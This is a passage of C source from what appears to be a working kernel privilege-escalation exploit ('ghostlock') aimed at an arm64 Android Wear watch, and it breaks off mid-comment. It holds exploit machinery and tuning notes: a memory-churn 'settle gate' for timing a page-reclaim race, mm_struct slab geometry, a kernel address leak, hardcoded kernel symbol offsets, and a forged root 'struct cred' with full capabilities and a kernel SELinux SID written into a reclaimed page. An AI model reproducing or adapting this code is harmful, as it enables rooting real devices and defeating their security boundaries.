    rate = churn_pages_per_sec(100);
  }
  pr_info("[idle] settled at %lld pages/s (calm<=%lld) after %d probes, "
          "%lldms\n", rate, calm, probes, spent);
}

/* ---------------------------------------------------------------------
 * ACCESS-LATENCY METRICS + THE SETTLE GATE.
 *
 * "Wait for the machine to calm down, then strike" -- the shape iOS-10 era
 * jailbreaks used, and the one the AFU measurements ask for.  While the watch is
 * unlocked it allocates pages thousands of times per second (measured ~3200
 * pages/s vs 0-32 at BFU), and that churn is what empties the free->reclaim
 * window: at AFU `prepare_kernel_page` lands on attempt 1 and the walk then
 * reads a page that is no longer ours.
 *
 * The obvious metric is unreadable from an app: /proc/vmstat is denied to
 * untrusted_app (avc: denied { read } proc_vmstat app=com.stevezmt.glwear), so
 * the old [churn] line printed 0 pages/s in the Wear app and GHOSTLOCK_IDLE
 * never waited -- a blind gate is worse than no gate, it always reports "quiet".
 * So: first readable source wins, and the choice is logged.
 *   1. /proc/pressure/memory  PSI `full ... total=` = cumulative memory-stall
 *      microseconds; its per-second delta is the cleanest signal available.
 *   2. /proc/vmstat pgalloc_*  shells can read it, apps cannot.
 *   3. /proc/meminfo MemFree   readable everywhere, coarse.
 */
enum { SETTLE_METRIC_NONE = 0, SETTLE_METRIC_PSI = 1,
       SETTLE_METRIC_VMSTAT = 2, SETTLE_METRIC_MEMFREE = 3,
       SETTLE_METRIC_CPUSTAT = 4 };

static int g_settle_metric;

static const char *settle_metric_name(void) {
  switch (g_settle_metric) {
    case SETTLE_METRIC_PSI:     return "psi-full-stall-us/s";
    case SETTLE_METRIC_VMSTAT:  return "vmstat-pages/s";
    case SETTLE_METRIC_MEMFREE: return "memfree-kB/s";
    case SETTLE_METRIC_CPUSTAT: return "cpu-kwork-ji/s";
    default:                    return "none";
  }
}

static long long psi_full_total(void) {
  FILE *f = fopen("/proc/pressure/memory", "r");
  if (!f) return -1;
  char line[256];
  long long out = -1;
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, "full", 4) != 0) continue;
    char *p = strstr(line, "total=");
    if (p) { out = strtoll(p + 6, NULL, 10); break; }
  }
  fclose(f);
  return out;
}

/* Per-CPU "kernel work" jiffies, summed over every online CPU:
 *
 *     cpuN  user nice system idle iowait irq softirq steal ...
 *                  ^0    ^1     ^2   ^3     ^4   ^5     ^6
 *     sum of fields 2 (system) + 5 (irq) + 6 (softirq)
 *
 * WHY THIS AND NOT vmstat: the reclaim's rendezvous is won on the PCP list of
 * ONE cpu -- the block is handed over only if the next order-2 allocation on
 * THAT cpu pops it, and every allocation is either a syscall (-> `system`) or
 * an interrupt/softirq refill (-> `irq`/`softirq`).  vmstat's pgalloc_* is a
 * system-wide allocation count, so it can read "quiet" while the cpu we are
 * pinned to is exactly the busy one.  /proc/stat is per-cpu, world-readable in
 * every domain (measured: readable as uid 2000 while /proc/pressure/* is
 * DENIED), and costs one small read.
 *
 * Hmm -- one honesty note: this counts jiffies, not allocations, and it is
 * summed over all CPUs rather than only the two we pin to.  It is therefore a
 * PROXY for the interlopers, not a measurement of them; what it does measure
 * exactly is whether the machine is doing kernel work at all, which is the
 * precondition the old absolute threshold on vmstat failed to test. */
static long long cpu_kwork_jiffies(void) {
  FILE *f = fopen("/proc/stat", "r");
  if (!f) return -1;
  char line[256];
  long long total = 0;
  int cpus = 0;
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, "cpu", 3) != 0) continue;
    if (line[3] < '0' || line[3] > '9') continue;   /* skip the "cpu " summary */
    /* CAREFUL: line+3 still starts with the CPU NUMBER, so the first %lld of
     * this sscanf is the cpu index, NOT `user`.  The mapping is therefore
     *     v[0]=cpu v[1]=user v[2]=nice v[3]=system v[4]=idle
     *     v[5]=iowait v[6]=irq v[7]=softirq v[8]=steal v[9]=guest
     * The first version of this function forgot that and summed
     * v[2]+v[5]+v[6] -- nice + iowait + irq, three fields that barely move --
     * and consequently reported 0..2 jiffies/s on a device whose real
     * system+irq+softirq rate is ~4/s idle and tens during churn.  A metric
     * that reads ~0 makes every sample look calm, which is the exact failure
     * mode this whole change exists to remove; the bug was caught only by
     * sampling /proc/stat by hand and comparing. */
    long long v[10] = {0};
    int n = sscanf(line + 3, "%lld %lld %lld %lld %lld %lld %lld %lld %lld %lld",
                   &v[0], &v[1], &v[2], &v[3], &v[4],
                   &v[5], &v[6], &v[7], &v[8], &v[9]);
    if (n < 8) continue;
    total += v[3] + v[6] + v[7];            /* system + irq + softirq */
    cpus++;
  }
  fclose(f);
  return cpus ? total : -1;
}

/* Monotone counter for the chosen metric, or -1 when unreadable. */
static long long settle_counter(void) {
  if (!g_settle_metric) {
    /* Ladder: the FIRST readable source wins, and the choice is logged.
     *
     * Order matters.  /proc/pressure/* is the best signal when it is readable,
     * but on this device it is DENIED to the shell domain (measured
     * 2026-10-07: readable only while permissive), which used to silently
     * demote the gate to `vmstat-pages/s <= 80` -- an ABSOLUTE threshold that
     * this machine almost never reaches (measured fire rates 10..2780), so the
     * gate burned its 20 s cap and fired anyway, on a machine that was busy.
     * That is the opposite of what a settle gate is for, and the logs show it:
     * runs whose settle actually reached its own threshold hit the first walk
     * 6/7, runs that fired on the cap hit it 27/57.
     *
     * cpu-kwork-ji/s is readable in EVERY domain, so it goes ahead of vmstat:
     * it is the per-cpu kernel-work rate, i.e. the closest readable proxy for
     * "something else is allocating on the cores we are about to use". */
    if (psi_full_total() >= 0) {
      g_settle_metric = SETTLE_METRIC_PSI;
    } else if (cpu_kwork_jiffies() >= 0) {
      g_settle_metric = SETTLE_METRIC_CPUSTAT;
    } else if (vmstat_alloc_pages() != 0) {
      g_settle_metric = SETTLE_METRIC_VMSTAT;
    } else {
      g_settle_metric = SETTLE_METRIC_MEMFREE;
    }
    pr_info("[settle] churn metric = %s\n", settle_metric_name());
  }
  switch (g_settle_metric) {
    case SETTLE_METRIC_PSI: {
      long long v = psi_full_total();
      return v;
    }
    case SETTLE_METRIC_CPUSTAT: {
      long long v = cpu_kwork_jiffies();
      return v;
    }
    case SETTLE_METRIC_VMSTAT: {
      unsigned long long v = vmstat_alloc_pages();
      return v ? (long long)v : -1;
    }
    default: {
      unsigned long v = meminfo_kb("MemFree");
      return v ? (long long)v : -1;
    }
  }
}

/* |change| of the metric per second, measured over `ms`.  -1 = unreadable. */
static long long settle_rate(int ms) {
  long long a = settle_counter();
  long long t0 = now_ms();
  usleep((useconds_t)ms * 1000);
  long long b = settle_counter();
  long long dt = now_ms() - t0;
  if (dt <= 0) dt = 1;
  if (a < 0 || b < 0) return -1;
  long long d = b - a;
  if (d < 0) d = -d;
  return d * 1000 / dt;
}

/* FLOOR only.  What counts as quiet depends on the units, and every one of
 * these numbers is a guess about a machine we do not control -- which is why
 * the gate below no longer trusts them as the criterion (see the relative
 * threshold in settle_gate()).  They now mean "do not call it calm below
 * this", a backstop against a metric that reads a suspicious zero. */
static long long settle_calm(void) {
  switch (g_settle_metric) {
    case SETTLE_METRIC_PSI:     return 20000;  /* 20 ms stalled per second = 2% */
    /* No absolute floor.  Measured on this unit: an idle device sits at ~4
     * system+irq+softirq jiffies/s, so ANY useful-looking floor (the first
     * version used 20) would have been just as unreachable as the 80 pages/s
     * it replaced -- the same mistake twice.  The relative rule is the
     * criterion; this only has to be a number that cannot wrongly pass. */
    case SETTLE_METRIC_CPUSTAT: return 0;
    case SETTLE_METRIC_VMSTAT:  return 80;     /* pages/s */
    /* 2026-10-10: was 2048.  In the untrusted_app domain this MemFree fallback
     * is the ONLY machine-wide signal available, and the 2048 backstop was
     * load-bearing in the WRONG direction: measured sample log
     *   +55.0s memfree-kB/s=4487 thr<=2048 (best=100) quiet=0/3
     * shows the device DOES reach best=100, but thr=max(2048, 100*1.25)=2048,
     * so the gate fired on the first samples <=2048 (~200..500) -- still busy --
     * instead of at the machine's own quietest moment.  Dropping the backstop to
     * 256 lets the RELATIVE rule (best*1.25) be the criterion here, which is
     * what it is for the cpu-kwork metric (floor 0). */
    default:                    return 256;    /* kB/s of MemFree movement */
  }
}

/* Opt in with GHOSTLOCK_SETTLE=1 (the Wear app's FULL/W1 buttons do).
 *   GHOSTLOCK_SETTLE_MAXMS   stop waiting after this (default 600000 = 10 min)
 *   GHOSTLOCK_SETTLE_MINMS   keep waiting this long even once quiet (default 0)
 *   GHOSTLOCK_SETTLE_QUIET   consecutive quiet samples required (default 3)
 *   GHOSTLOCK_SETTLE_WINDOW  ms per sample (default 5000)
 * MINMS is the "wait a few hundred seconds after unlock" knob: the watch goes
 * quiet about 20 s after unlock, but the things that make AFU fail (deferred
 * app starts, sync, services coming up) can land later than the first quiet
 * window.
 * One line per sample, so the settling curve is evidence rather than faith. */
void settle_gate(void) {
  const char *e = getenv("GHOSTLOCK_SETTLE");
  if (!(e && *e && strcmp(e, "0") != 0)) {
    return;
  }
  long long max_ms = 600000, min_ms = 0;
  int need = 3, win = 5000;
  {
    const char *v = getenv("GHOSTLOCK_SETTLE_MAXMS");
    if (v && *v) max_ms = strtoll(v, NULL, 0);
    v = getenv("GHOSTLOCK_SETTLE_MINMS");
    if (v && *v) min_ms = strtoll(v, NULL, 0);
    v = getenv("GHOSTLOCK_SETTLE_QUIET");
    if (v && *v) need = (int)strtol(v, NULL, 0);
    v = getenv("GHOSTLOCK_SETTLE_WINDOW");
    if (v && *v) win = (int)strtol(v, NULL, 0);
  }
  if (need < 1) need = 1;
  if (win < 200) win = 200;
  if (max_ms < win) max_ms = win;
  if (min_ms > max_ms) min_ms = max_ms;

  settle_counter();                       /* picks + logs the metric */
  /* APP-DOMAIN FALLBACK MUST NOT WAIT FOR THE CAP.
   *
   * In untrusted_app the good metrics (/proc/stat, /proc/vmstat, /proc/pressure)
   * are all SELinux-denied, so the gate is forced onto MemFree-kB/s -- a coarse
   * signal that on this watch bounces and essentially never produces `need`
   * consecutive quiet samples.  Measured 2026-10-10 (approute-bfu2/payload.log):
   * it ran the full 180 s cap and fired with "[CAP -- never found a quiet
   * moment]", i.e. in whatever churn existed at T+180s -- exactly the state the
   * gate exists to avoid.  When the metric is the degraded fallback, fire at the
   * first quiet sample instead (need=1): a relative-threshold sample after
   * MINMS is close to this run's own best, which is the best we can do here. */
  if (g_settle_metric == SETTLE_METRIC_MEMFREE && need > 1) need = 1;
  long long calm = settle_calm();
  long long spent = 0, rate = -1, best = -1;
  int quiet = 0, samples = 0;
  pr_info("[settle] waiting for the machine's own quietest moment "
          "(floor %lld %s, need %d consecutive samples, min %lldms, "
          "cap %lldms, window %dms)\n", calm,
          settle_metric_name(), need, min_ms, max_ms, win);
  while (spent < max_ms && (quiet < need || spent < min_ms)) {
    int this_win = win;
    if (spent + this_win > max_ms) this_win = (int)(max_ms - spent);
    if (this_win < 200) break;
    rate = settle_rate(this_win);
    spent += this_win;
    samples++;
    /* RELATIVE criterion, not an absolute one.
     *
     * The old test was `rate <= <a constant>` -- 80 pages/s for the metric this
     * device actually selects.  A constant cannot be right for every machine,
     * and on THIS machine it was wrong in the worst way: measured fire rates
     * are 10..2780 pages/s, so the gate usually never satisfied its own test,
     * burned its 20 s cap, and fired anyway -- during exactly the churn it
     * exists to avoid.  The cost is visible in the logs: runs whose settle did
     * reach the absolute threshold hit the first walk 6/7, runs that fired on
     * the cap hit it 27/57.
     *
     * "Quiet" is therefore defined against this run's OWN history: fire when
     * the current sample is within 25% of the quietest sample seen so far.
     * That still waits out a storm (best only ever falls, so a later spike
     * cannot satisfy it) while remaining satisfiable on a machine that never
     * gets absolutely idle -- which is the normal state of an Android watch.
     * The floor stays, so a metric reading an impossible 0 cannot make the gate
     * pass instantly. */
    if (rate >= 0 && (best < 0 || rate < best)) best = rate;
    long long thr = calm;
    if (best >= 0) {
      long long rel = best + best / 4;
      if (rel > thr) thr = rel;
    }
    if (rate >= 0 && rate <= thr) quiet++;
    else quiet = 0;
    pr_info("[settle] +%lld.%01llds %s=%lld thr<=%lld (best=%lld) quiet=%d/%d\n",
            spent / 1000, (spent % 1000) / 100, settle_metric_name(), rate,
            thr, best, quiet, need);
  }
  pr_success("[settle] firing: %s=%lld (best=%lld, floor=%lld) after %lldms, "
             "%d samples%s\n", settle_metric_name(), rate, best, calm, spent,
             samples, (spent >= max_ms ? " [CAP -- never found a quiet moment]" : ""));
}

void diag_snap(const char *tag) {
  static unsigned long base_num, base_unrecl;
  static int have_base;
  if (!g_diag) {
    return;
  }
  unsigned long num = 0, slabs = 0, act = 0;
  int slab_err = 0, zone_err = 0;
  int slab_ok = diag_slab_line(&num, &slabs, &act, &slab_err);
  unsigned long best = 0;
  int zones = 0;
  for (int i = 0; i < DIAG_SAMPLES; i++) {
    int n = diag_unreclaimable(&best, &zone_err);
    if (n > 0) {
      zones = n;
      break;
    }
  }
  if (!slab_ok || zones == 0) {
    pr_info("[diag] %-22s unreadable: slab=%d(errno=%d) zone=%d(errno=%d)\n",
            tag, slab_ok, slab_err, zones, zone_err);
    log_sync();
    return;
  }
  if (!have_base) {
    base_num = num;
    base_unrecl = best;
    have_base = 1;
  }
  pr_info("[diag] %-22s mm num=%lu (d%+ld) slabs=%lu unrecl=%lu (d%+ld) "
          "act=%lu zones=%d\n",
          tag, num, (long)(num - base_num), slabs, best,
          (long)(best - base_unrecl), act, zones);
  log_sync();
}

static unsigned log2_ceil_u(unsigned v) {
  unsigned o = 0;
  while (((size_t)PAGE_SIZE << o) < (size_t)v && o < 20) {
    o++;
  }
  return o;
}

/* SLUB mm/slub.c calculate_order() for the mm_struct cache. */
static unsigned mm_slab_order_formula(size_t size) {
  unsigned ncpu = 4;
  unsigned min_objects;
  unsigned base, order;

  FILE *f = fopen("/sys/devices/system/cpu/possible", "r");
  if (f) {
    char line[128] = {0};
    if (fgets(line, sizeof(line), f)) {
      unsigned lo = 0, hi = 0;
      if (sscanf(line, "%u-%u", &lo, &hi) == 2 && hi >= lo && hi < 1024) {
        ncpu = hi + 1;
      }
    }
    fclose(f);
  }

  /* min_objects = 4 * (fls(nr_cpus) + 1); slub_min_objects defaults to 0 and
   * a cmdline override only raises the object count, so this is a lower
   * bound on the slab order. */
  {
    unsigned v = ncpu, fls = 0;
    while (v) {
      v >>= 1;
      fls++;
    }
    min_objects = ncpu ? 4 * (fls + 1) : 16;
  }

  /* SLUB starts at max(slub_min_order, get_order(min_objects * size)) and
   * widens the acceptable waste; mm_struct is never larger than order 3. */
  base = log2_ceil_u(min_objects * size);
  for (order = base; order <= 3; order++) {
    unsigned slab_size = (unsigned)((size_t)PAGE_SIZE << order);
    unsigned rem = size ? slab_size % (unsigned)size : 0;
    if (rem <= slab_size / 16) {
      break;
    }
  }
  return order;
}

/* /proc/slabinfo is world-readable on some builds and reports the exact
 * (objsize, objperslab, pagesperslab) triple, so prefer it over the formula. */
static unsigned mm_slab_order_slabinfo(size_t *objsize_out) {
  FILE *f = fopen("/proc/slabinfo", "r");
  if (!f) {
    return 0;
  }
  char line[512];
  unsigned order = 0;
  while (fgets(line, sizeof(line), f)) {
    if (strncmp(line, "mm_struct ", 10) != 0) {
      continue;
    }
    char name[64];
    unsigned long active = 0, num = 0, objsize = 0;
    unsigned long objperslab = 0, pagesperslab = 0;
    if (sscanf(line, "%63s %lu %lu %lu %lu %lu", name, &active, &num, &objsize,
               &objperslab, &pagesperslab) == 6) {
      if (objsize_out) {
        *objsize_out = objsize;
      }
      if (pagesperslab > 0) {
        order = log2_ceil_u(pagesperslab * PAGE_SIZE) ;
      }
    }
    break;
  }
  fclose(f);
  return order;
}

/* Resolve the mm_struct slab order once, before any geometry is used. */
unsigned resolve_mm_slab_order(void) {
  if (g_mm_slab_order) {
    return g_mm_slab_order;
  }
  if (active_offsets && active_offsets->mm_slab_order) {
    g_mm_slab_order = active_offsets->mm_slab_order;
    pr_success("mm slab order=%u source=offsets entry slab=%zu bytes\n",
               g_mm_slab_order, (size_t)PAGE_SIZE << g_mm_slab_order);
    return g_mm_slab_order;
  }
  size_t objsize = 0;
  unsigned order = mm_slab_order_slabinfo(&objsize);
  if (order >= 1 && order <= MM_SLAB_ORDER_MAX) {
    if (objsize && objsize != mm_struct_sz()) {
      /* a mismatch would mean the leak stride is wrong too, which is fatal */
      pr_warning("mm slab: slabinfo objsize=%zu but mm_struct_sz()=%zu\n",
                 objsize, (size_t)mm_struct_sz());
    }
    g_mm_slab_order = order;
    pr_success("mm slab order=%u source=slabinfo objsize=%zu slab=%zu bytes "
               "objs_per_slab=%zu\n",
               g_mm_slab_order, objsize, (size_t)PAGE_SIZE << g_mm_slab_order,
               ((size_t)PAGE_SIZE << g_mm_slab_order) / mm_struct_sz());
    return g_mm_slab_order;
  }
  order = mm_slab_order_formula(mm_struct_sz());
  if (order < 1 || order > MM_SLAB_ORDER_MAX) {
    order = MM_SLAB_ORDER_DEFAULT;
  }
  g_mm_slab_order = order;
  pr_success("mm slab order=%u source=calculate_order slab=%zu bytes "
             "objs_per_slab=%zu\n",
             g_mm_slab_order, (size_t)PAGE_SIZE << g_mm_slab_order,
             ((size_t)PAGE_SIZE << g_mm_slab_order) / mm_struct_sz());
  return g_mm_slab_order;
}

void setup_kernelsnitch(void) {
  resolve_mm_slab_order();
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  ks = kernelsnitch_setup(
      mm_struct_sz(), MM_SLAB_ORDER, cpu_count, KSNITCH_COLLISIONS, 0);
}

int kernelsnitch_collisions_ready(void) {
  return kernelsnitch_found_collisions(ks);
}

void run_kernelsnitch_bruteforce(void) {
  kernelsnitch_bruteforce(ks);
}

uintptr_t current_kernelsnitch_mm_struct(void) {
  return ks->mm_struct;
}

uintptr_t cleanup_kernelsnitch(void) {
  uintptr_t leaked = kernelsnitch_cleanup(ks);
  ks = NULL;
  return leaked;
}

void read_first_line(const char *path, char *buf, size_t len) {
  if (!len) {
    return;
  }
  snprintf(buf, len, "unreadable");
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  ssize_t n = read(fd, buf, len - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    errno = saved_errno;
    snprintf(buf, len, "unreadable");
    return;
  }
  buf[n] = 0;
  buf[strcspn(buf, "\r\n")] = 0;
}

/* ---------------------------------------------------------------------------
 * WHICH MACHINE IS THIS?  (AFU or BFU, and what the allocator looks like)
 *
 * Round 71 lost an entire round to this: every "AFU test" had actually been a
 * BFU test, and nothing in the log recorded the lock state -- so the two states
 * had to be guessed back from /proc long after the run.  Every quantity that
 * decides whether the free->reclaim handoff can win (free pages, free order-2
 * blocks, mm_struct slabs, allocation churn) differs between them, so print
 * them once, here, before anything else has touched the heap.
 *
 * AFU cannot be detected from inside this process without root: the
 * authoritative signal is `dumpsys user` (RUNNING_UNLOCKED) and the cheap one
 * is the vold property `sys.user.0.ce_available`, which flips to "true" only
 * once credential-encrypted storage is mounted.  Neither is reachable from a
 * static native binary without a fork/exec, so the *wrapper shell script* --
 * which has getprop -- passes it in as GHOSTLOCK_CE.  The numeric digest below
 * is the part that must never be missing: with it an AFU run is recognisable
 * from the log alone (measured 2026-10-01: AFU = ~425 procs, MemFree ~27 MB,
 * zone_free ~9.9k pages; BFU = ~210 MB MemFree).
 * ------------------------------------------------------------------------- */
static void log_machine_state(void) {
  unsigned long memfree = meminfo_kb("MemFree");
  unsigned long memavail = meminfo_kb("MemAvailable");
  unsigned long swapfree = meminfo_kb("SwapFree");
  /* Free pages of the first populated zone.  NR_FREE_PAGES here is the buddy
   * free count *including* the pages parked on the per-CPU lists, i.e. the
   * number that decides whether an order-2 slab allocation can be served
   * directly (target pageblock is UNMOVABLE by construction) or has to go
   * through __rmqueue_fallback() (pageblock type becomes a lottery). */
  unsigned long zone_free = 0, zone_managed = 0, zone_batch = 0, zone_high = 0;
  unsigned long pcp_sum = 0, pcp_max = 0;
  {
    FILE *f = fopen("/proc/zoneinfo", "r");
    if (f) {
      char line[256];
      while (fgets(line, sizeof(line), f)) {
        unsigned long v = 0;
        if (sscanf(line, " pages free %lu", &v) == 1 && !zone_free) {
          zone_free = v;
        } else if (sscanf(line, " managed %lu", &v) == 1 && !zone_managed) {
          zone_managed = v;
        } else if (sscanf(line, " batch: %lu", &v) == 1 && !zone_batch) {
          zone_batch = v;
        } else if (sscanf(line, " high: %lu", &v) == 1 && !zone_high) {
          zone_high = v;
        } else if (sscanf(line, " count: %lu", &v) == 1) {
          pcp_sum += v;
          if (v > pcp_max) pcp_max = v;
        }
      }
      fclose(f);
    }
  }
  unsigned long mmn = 0, mms = 0, mma = 0;
  int mmerr = 0;
  int mmok = diag_slab_line(&mmn, &mms, &mma, &mmerr);
  int procs = 0;
  {
    DIR *d = opendir("/proc");
    if (d) {
      struct dirent *e;
      while ((e = readdir(d)) != NULL) {
        const char *p = e->d_name;
        if (*p < '0' || *p > '9') continue;
        while (*p >= '0' && *p <= '9') p++;
        if (*p == 0) procs++;
      }
      closedir(d);
    }
  }
  unsigned long long a0 = vmstat_alloc_pages();
  usleep(120000);
  unsigned long long a1 = vmstat_alloc_pages();
  const char *ce = getenv("GHOSTLOCK_CE");
  pr_success("state pid=%d ce=%s procs=%d memfree=%lu kB memavail=%lu kB "
             "swapfree=%lu kB zone_free=%lu zone_managed=%lu pcp_sum=%lu "
             "pcp_max=%lu batch=%lu high=%lu mm_struct=%s%lu/%lu/%lu "
             "alloc_pages_per_s=%llu\n",
             getpid(), (ce && *ce) ? ce : "?", procs, memfree, memavail,
             swapfree, zone_free, zone_managed, pcp_sum, pcp_max, zone_batch,
             zone_high, mmok ? "" : "?", mmn, mms, mma, a1 - a0);
}

void log_startup_context(void) {
  char attr[256];
  char enforce[32];
  char status[4096];
  char limits[160] = "NoNewPrivs=? Seccomp=? Seccomp_filters=?";
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, status, sizeof(status) - 1);
    close(fd);
    if (n > 0) {
      status[n] = 0;
      const char *names[] = {"NoNewPrivs:", "Seccomp:", "Seccomp_filters:"};
      char values[3][32] = {"?", "?", "?"};
      for (size_t i = 0; i < 3; i++) {
        char *p = strstr(status, names[i]);
        if (p) {
          p += strlen(names[i]);
          while (*p == '\t' || *p == ' ') {
            p++;
          }
          size_t len = strcspn(p, "\r\n");
          if (len >= sizeof(values[i])) {
            len = sizeof(values[i]) - 1;
          }
          memcpy(values[i], p, len);
          values[i][len] = 0;
        }
      }
      snprintf(limits, sizeof(limits), "NoNewPrivs=%s Seccomp=%s "
               "Seccomp_filters=%s", values[0], values[1], values[2]);
    }
  }
  struct timespec boot;
  clock_gettime(CLOCK_BOOTTIME, &boot);
  double boot_ms = boot.tv_sec * 1000.0 + boot.tv_nsec / 1e6;
  /* same clock as printk's [timestamp], so a native log line maps onto dmesg */
  pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u boot_ms=%.0f "
             "attr=%s enforce=%s\n",
             getpid(), getuid(), geteuid(), getgid(), getegid(), boot_ms, attr,
             enforce);
  pr_success("startup limits pid=%d %s\n", getpid(), limits);
  pr_success("build config pid=%d label=%s slide=pselect main=pselect route=%s "
             "mcast_off=%u\n",
             getpid(), BUILD_VARIANT_LABEL,
             multicast_route_selected() ? "multicast"
                                        : (tcp_route_selected() ? "tcp" : "pselect"),
             multicast_waiter_off());
  log_sync();
  pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
             "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
             "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
             getpid(), (unsigned long long)P0_PHYS_OFFSET,
             (unsigned long long)p0_kernel_phys_load,
             (unsigned long long)P0_KERNEL_PHYS_DELTA,
             (unsigned long long)SLIDE_NFULNL_LOGGER,
             (unsigned long long)SLIDE_RANDOM_BOOT_ID_DATA,
             (unsigned long long)SLIDE_INIT_TASK,
             (unsigned long long)SLIDE_ROOT_TASK_GROUP,
             (unsigned long long)SLIDE_SYSCTL_BOOTID);
  log_machine_state();
}

void disable_rseq_for_thread(void) {
  return;
}

long futex_op(uint32_t *uaddr, int op, uint32_t val,
              const struct timespec *timeout, uint32_t *uaddr2,
              uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

long sched_setattr_tid(int tid, int nice_value) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = 3;    /* SCHED_BATCH — nice change triggers PI walk (pi=true) */
  attr.sched_nice = nice_value;
  errno = 0;
  long ret = syscall(274, tid, &attr, 0);
  if (ret != 0) {
    pr_warning("sched_setattr(%d,BATCH,nice=%d) ret=%ld errno=%d\n", tid, nice_value, ret, errno);
  }
  return ret;
}

/* Bootloader-selected physical load address. */
uint64_t p0_kernel_phys_load = P0_KERNEL_PHYS_LOAD;

uint64_t g_direct_map_end = DIRECT_MAP_END;

/* Selected entry's init_cred image address. */
uintptr_t g_init_cred_image;

void init_p0_profile(void) {
  pr_info("p0 kernel_phys_load=%016llx delta=%016llx\n",
          (unsigned long long)p0_kernel_phys_load,
          (unsigned long long)(p0_kernel_phys_load - P0_PHYS_OFFSET));
  resolve_mm_slab_order();
}

uintptr_t p0_data_alias(uintptr_t image_addr) {
  uintptr_t off = image_addr - KIMAGE_TEXT_BASE;
  uintptr_t phys = p0_kernel_phys_load + off;
  return ((phys - P0_PHYS_OFFSET) | P0_PAGE_OFFSET);
}

uintptr_t data_addr(uintptr_t image_addr) {
  return p0_data_alias(image_addr);
}

void put64(unsigned char *p, size_t off, uint64_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put32(unsigned char *p, size_t off, uint32_t value) {
  memcpy(p + off, &value, sizeof(value));
}

/* ---- SYNTHETIC CREDENTIAL -- ported from upstream fill_profile_cred_copy ----
 *
 * Upstream never installs the LIVE init_cred.  It synthesizes a self-contained
 * `struct cred` inside the reclaimed page (usage + full cap sets + the four
 * reference objects resolved from profile images) and points the task at THAT.
 * Consequences upstream relies on and the port did not have: the rb_erase
 * relink collateral lands inside our own page (not on init_cred), so there is
 * no head to repair (no W2b) and no second pointer to write (no real_cred
 * pair), and the child needs no userspace setresuid() because uid/gid already
 * read 0.  The live-init_cred swap was the port's whole W2 wall (round140).
 *
 * Layout = the dace (5.15.144 arm64) `struct cred`:
 *   +0x00 usage(4);  +0x04..+0x24 uid/gid/... (all 0 by memset)
 *   +0x30/+0x38/+0x40 cap_permitted/effective/bset
 *   +0x78 security -> a synthetic task_security_struct (permissive, so a
 *         synthetic SID is enough; a NULL here dies in
 *         selinux_file_permission, measured 2026-09-29)
 *   +0x80 user, +0x88 user_ns, +0x90 ucounts, +0x98 group_info
 * The four reference images are the init_* statics; their image offsets are the
 * tightly-numeric values from the dace profile's cred block, resolved exactly
 * like INIT_CRED (KIMAGE_TEXT_BASE + off, then data_addr() to the direct map).
 */
#define GL_CRED_SEC_OFF      0x78
#define GL_CRED_REF_OFF      0x80
#define GL_INIT_USER_OFF     0x02AA3580ULL /* init_user */
#define GL_INIT_USER_NS_OFF  0x02C499E0ULL /* init_user_ns */
#define GL_INIT_UCOUNTS_OFF  0x02AA3AF0ULL /* init_ucounts */
#define GL_INIT_GROUPS_OFF   0x02AA3628ULL /* init_groups */

static void fill_init_cred_copy(unsigned char *p, size_t off, uintptr_t cred_kaddr) {
  unsigned char *c = p + off;
  memset(c, 0, 176);                    /* struct cred copy_size (profile) */
  put32(c, 0x00, 256);                  /* usage (profile usage_value) */
  put64(c, 0x30, 0xFFFFFFFFFFFFFFFFULL);/* cap_permitted */
  put64(c, 0x38, 0xFFFFFFFFFFFFFFFFULL);/* cap_effective */
  put64(c, 0x40, 0xFFFFFFFFFFFFFFFFULL);/* cap_bset */
  /* synthetic task_security_struct placed right after the copy: osid = sid = 1
   * (SECINITSID_KERNEL).  Its kernel address is cred_kaddr + 0x100. */
  put64(c, GL_CRED_SEC_OFF, cred_kaddr + 0x100);
  put64(p, off + 0x100, 0x0000000100000001ULL);
  put64(p, off + 0x108, 0);
  put64(p, off + 0x110, 0);
  put64(p, off + 0x118, 0);
  put64(c, GL_CRED_REF_OFF + 0x00, data_addr(KIMAGE_TEXT_BASE + GL_INIT_USER_OFF));
  put64(c, GL_CRED_REF_OFF + 0x08, data_addr(KIMAGE_TEXT_BASE + GL_INIT_USER_NS_OFF));
  put64(c, GL_CRED_REF_OFF + 0x10, data_addr(KIMAGE_TEXT_BASE + GL_INIT_UCOUNTS_OFF));
  put64(c, GL_CRED_REF_OFF + 0x18, data_addr(KIMAGE_TEXT_BASE + GL_INIT_GROUPS_OFF));
}

/* GHOSTLOCK_SYNTH_CRED=1: W2 installs the synthetic cred above (upstream model)
 * instead of the live init_cred.  Default 0 = the old live-init_cred path, so a
 * regression is one env var away. */
static int synth_cred_enabled(void) {
  const char *e = getenv("GHOSTLOCK_SYNTH_CRED");
  return e && *e && strcmp(e, "0") != 0;
}

/* GHOSTLOCK_FAKE_OWNER=1 -- port of upstream's route owner model.
 *
 * Upstream sets the forged lock's OWNER to its own crafted task_struct in the
 * page (support/util.cpp:380 `put64(p, LOCK_OFF+0x18, fake_task | 1)`), with the
 * fake-task body fully populated a few lines below.  rt_mutex_adjust_prio_chain
 * boosts the lock owner, i.e. it writes into owner->pi_blocked_on /
 * owner->pi_waiters -- so with a fake owner those writes land in OUR page and no
 * real task is perturbed.  The port instead forced the owner to a REAL task
 * ("Owner MUST be a real task_struct", see the old comment below), which is why
 * it needed the kernel-task owner pool and why, before W1 makes perf usable, the
 * owner collapsed to init_task and the walk followed a stale PI link through
 * init_task's tree (the +0x14b0/+0x1b0/+0xfa8 crash family -- and the reason W1
 * itself is unstable in the app domain).  Setting the owner to our fake task
